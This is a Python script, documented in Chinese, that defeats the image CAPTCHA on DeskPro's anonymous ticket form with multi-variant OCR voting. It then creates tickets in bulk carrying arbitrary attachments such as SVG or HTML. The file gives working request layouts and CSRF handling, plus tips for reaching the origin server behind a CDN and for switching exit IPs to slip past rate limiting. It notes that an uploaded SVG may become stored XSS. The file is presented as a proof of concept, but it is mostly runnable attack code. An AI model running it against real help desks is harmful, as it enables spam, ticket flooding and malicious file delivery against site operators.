#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DeskPro 匿名工单图形验证码 OCR 穿透 + 携带附件批量建单
================================================================

适用版本：DeskPro 2026.x（实测 2026.4.17）
入口：GET /en-US/new-ticket                  （匿名，无 Cookie 亦可）
取图：GET /en-US/generate-captcha/gcb_captcha?n=<hash>   （image/jpeg，150x40）
提交：POST /en-US/new-ticket                 （multipart/form-data）
成功：302 Location: /en-US/thank-you/<ticket_id>?is_confirmed_user=0
附件：ticket[attachments][N][blob][upload]，任意 Content-Type 直接接收（实测 SVG）
旁路：POST /en-US/attachments/captcha        （同样要过这张验证码，换取 blob id）

用法
----
  pip install requests ddddocr pillow
  python deskpro_ticket_captcha_ocr_bypass.py \
      --base https://support.example.com \
      --name probe --email probe@example.com \
      --subject "probe" --body "probe body" \
      --attach x.svg --repeat 3

  源站直连（DNS 被泛解析/CDN 时）：优先 hosts 文件或 curl --resolve；
  --connect-ip 是「连 IP + 自带 Host 头」的退化方案，SNI 严格时可能失败。

判据
----
  HTTP 302 + Location 含 /thank-you/   => 验证码已过，工单创建成功
  HTTP 200 重新渲染表单                => 验证码错，重取重试
  HTTP 403 / 419                       => CSRF / 风控
  302 到登录页                         => 该实例关闭了匿名建单

请求骨架（实测原件，域名/邮箱已脱敏）
------------------------------------
  GET /en-US/new-ticket HTTP/1.1
  Host: <host>                       # 无 Cookie
  -> 200，表单含 name="ticket[captcha][captcha]" 与
     /en-US/generate-captcha/gcb_captcha?n=<hash>

  GET /en-US/generate-captcha/gcb_captcha?n=<hash> HTTP/1.1
  -> 200 image/jpeg 150x40

  POST /en-US/new-ticket HTTP/1.1
  Content-Type: multipart/form-data; boundary=...
  Cookie: _dp_csrf_token=<token>

  ticket[person][user_name]=probe
  ticket[person][user_email][email]=probe@example.com
  ticket[department]=1
  ticket[subject]=probe
  ticket[message][message]=probe body
  ticket[attachments][0][blob][upload]=@x.svg;type=image/svg+xml
  ticket[captcha][captcha]=<ocr结果>
  ticket[_dp_csrf_token]=<token>
  ticket[submit]=

  -> 302 Location: /en-US/thank-you/<id>?is_confirmed_user=0

常见失败原因
------------
  * 把 OCR 失败当成「不可绕过」：先人工核对 1-2 张图校准字符集（本例 5 位小写字母、
    大小写不敏感）；投票无一致结果时加放大/锐化/去噪变体。
  * CSRF 不同步：_dp_csrf_token 必须同时在 cookie 与表单字段，且与取表单同一会话。
  * 附件被吞：字段名 ticket[attachments][N][blob][upload]，blob 这一层别漏。
  * DNS 落到 CDN/默认站：先取真实 A，再 --resolve / hosts；requests 要 trust_env=False，
    curl 要 --noproxy '*'。
  * 频率：连续建单会进队列/触发风控，建议 3-5s/单，必要时换出口。

安全边界
--------
只证明「人机门槛失效 + 匿名批量投递 + 任意类型附件落地」，不取得账号或后台权限。
SVG 直接访问为下载态（attachment + nosniff），是否成为可用 XSS 取决于其他组件是否内联渲染
（该站无 CSP，有 X-Content-Type-Options: nosniff、X-Frame-Options: SAMEORIGIN）。
"""

import argparse
import io
import os
import re
import sys
import time
import uuid

import requests
from PIL import Image, ImageFilter, ImageOps

try:
    import ddddocr
except ImportError:
    sys.exit("pip install ddddocr")

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36")

FORM_PATH = "/en-US/new-ticket"

MIME = {
    ".svg": "image/svg+xml", ".html": "text/html", ".htm": "text/html",
    ".png": "image/png", ".jpg": "image/jpeg", ".jpeg": "image/jpeg",
    ".pdf": "application/pdf", ".txt": "text/plain", ".zip": "application/zip",
}

_ENGINES = None


def engines():
    """ddddocr 标准模型 + beta 模型，两个各投一票。"""
    global _ENGINES
    if _ENGINES is None:
        _ENGINES = [
            ddddocr.DdddOcr(show_ad=False),
            ddddocr.DdddOcr(beta=True, show_ad=False),
        ]
    return _ENGINES


def preprocess(raw):
    """多预处理：原图/灰度/反色/三档二值化/反二值化/2x 放大/中值滤波。"""
    im = Image.open(io.BytesIO(raw)).convert("RGB")
    g = im.convert("L")
    out = {
        "raw": im,
        "gray": g,
        "inv": ImageOps.invert(g),
        "big2": im.resize((im.width * 2, im.height * 2), Image.LANCZOS),
    }
    for t in (80, 128, 180):
        out["bin%d" % t] = g.point(lambda p, t=t: 255 if p > t else 0)
    out["ibin"] = ImageOps.invert(g.point(lambda p: 255 if p > 128 else 0))
    gb = g.resize((g.width * 2, g.height * 2), Image.LANCZOS)
    out["med2"] = gb.filter(ImageFilter.MedianFilter(3))
    return out


def solve(raw, verbose=True):
    """返回 (best_text, votes)；投票为空时 best 为 None。"""
    votes = {}
    for _name, img in preprocess(raw).items():
        buf = io.BytesIO()
        img.convert("RGB").save(buf, "PNG")
        data = buf.getvalue()
        for eng in engines():
            try:
                txt = (eng.classification(data) or "").lower()
            except Exception:
                continue
            txt = re.sub(r"[^a-z0-9]", "", txt)
            if 3 <= len(txt) <= 6:          # 实测为 4-5 位小写字母
                votes[txt] = votes.get(txt, 0) + 1
    if verbose:
        print("[ocr] votes =", votes)
    if not votes:
        return None, votes
    best = sorted(votes.items(), key=lambda kv: (-kv[1], -len(kv[0])))[0][0]
    return best, votes


def new_session():
    s = requests.Session()
    s.trust_env = False                     # 不读环境代理
    s.headers.update({"User-Agent": UA, "Accept-Language": "en-US,en;q=0.9"})
    return s


def _host_of(base):
    return base.split("://", 1)[1].split("/", 1)[0]


def url_of(base, path, connect_ip=None):
    """--connect-ip 时改成连 IP，由 Host 头兜 vhost（SNI 严格时不适用）。"""
    if connect_ip:
        return "https://%s%s" % (connect_ip, path)
    return base + path


def get_form(s, base, connect_ip=None):
    h = {"Host": _host_of(base)} if connect_ip else {}
    r = s.get(url_of(base, FORM_PATH, connect_ip), headers=h,
              timeout=30, verify=False, allow_redirects=True)
    r.raise_for_status()
    html = r.text

    # 双提交 cookie：表单里的 ticket[_dp_csrf_token] 要同时写进 cookie
    m = re.search(r'''name=["']ticket\[_dp_csrf_token\]["'][^>]*?value=["']([^"']+)["']''', html)
    token = m.group(1) if m else uuid.uuid4().hex
    s.cookies.set("_dp_csrf_token", token)

    # 每次加载都换 n=<hash>，必须现取
    m = re.search(r'''["'](/[^"']*generate-captcha/[^"']+)["']''', html)
    cap_path = m.group(1).replace("&amp;", "&") if m else None
    return html, token, cap_path


def fetch_captcha(s, base, cap_path, connect_ip=None):
    url = cap_path if cap_path.startswith("http") else url_of(base, cap_path, connect_ip)
    h = {"Referer": url_of(base, FORM_PATH)}
    if connect_ip:
        h["Host"] = _host_of(base)
    r = s.get(url, headers=h, timeout=30, verify=False)
    r.raise_for_status()
    if r.content[:2] not in (b"\xff\xd8", b"\x89P"):
        raise RuntimeError("captcha 不是图片: %r" % r.content[:40])
    return r.content


def build_files(paths):
    files = []
    for i, p in enumerate(paths):
        ext = os.path.splitext(p)[1].lower()
        files.append((
            "ticket[attachments][%d][blob][upload]" % i,
            (os.path.basename(p), open(p, "rb"),
             MIME.get(ext, "application/octet-stream")),
        ))
    return files


def close_files(files):
    for _field, (_fh_name, fh, _mime) in files:
        try:
            fh.close()
        except Exception:
            pass


def submit(s, base, token, code, a, connect_ip=None):
    data = {
        "ticket[person][user_name]": a.name,
        "ticket[person][user_email][email]": a.email,
        "ticket[department]": str(a.department),
        "ticket[subject]": a.subject,
        "ticket[message][message]": a.body,
        "ticket[captcha][captcha]": code,
        "ticket[_dp_csrf_token]": token,
        "ticket[submit]": "",
    }
    files = build_files(a.attach or [])
    h = {"Referer": url_of(base, FORM_PATH)}
    if connect_ip:
        h["Host"] = _host_of(base)
    try:
        # files 非空 => requests 自动走 multipart/form-data
        return s.post(url_of(base, FORM_PATH, connect_ip), data=data,
                      files=files or None, headers=h,
                      timeout=60, verify=False, allow_redirects=False)
    finally:
        close_files(files)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://support.example.com")
    ap.add_argument("--connect-ip", default=None, help="源站 IP（可选，谨慎使用）")
    ap.add_argument("--name", default="probe")
    ap.add_argument("--email", default="probe@example.com")
    ap.add_argument("--department", default=1, type=int)
    ap.add_argument("--subject", default="probe")
    ap.add_argument("--body", default="probe body")
    ap.add_argument("--attach", nargs="*", default=[], help="附件路径，可多个")
    ap.add_argument("--repeat", type=int, default=1, help="连续建单次数")
    ap.add_argument("--retry", type=int, default=5, help="单次建单的最大验证码重试")
    ap.add_argument("--sleep", type=float, default=3.0)
    a = ap.parse_args()

    requests.packages.urllib3.disable_warnings()
    base = a.base.rstrip("/")

    ok = 0
    for n in range(a.repeat):
        for attempt in range(1, a.retry + 1):
            s = new_session()
            try:
                _html, token, cap_path = get_form(s, base, a.connect_ip)
                if not cap_path:
                    print("[-] 表单里没找到 generate-captcha 链接，先 dump HTML 确认版本")
                    return 2
                img = fetch_captcha(s, base, cap_path, a.connect_ip)
                code, _votes = solve(img)
                print("[*] #%d/%d try%d captcha=%r" % (n + 1, a.repeat, attempt, code))
                if not code:
                    continue
                r = submit(s, base, token, code, a, a.connect_ip)
                loc = r.headers.get("Location", "")
                print("    HTTP %s Location=%s" % (r.status_code, loc))
                if r.status_code in (301, 302, 303) and "/thank-you/" in loc:
                    ok += 1
                    tid = re.search(r"/thank-you/(\d+)", loc)
                    print("[+] 工单已创建 ticket_id=%s" % (tid.group(1) if tid else "?"))
                    break
                if r.status_code == 200:
                    continue          # 多半是验证码错，重取重试
                if r.status_code in (403, 419):
                    print("[-] CSRF/风控拦截，检查 cookie 与字段是否同源")
                    time.sleep(10)
            except Exception as e:
                print("[!] %s" % e)
        time.sleep(a.sleep)

    print("[=] 成功 %d / %d" % (ok, a.repeat))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())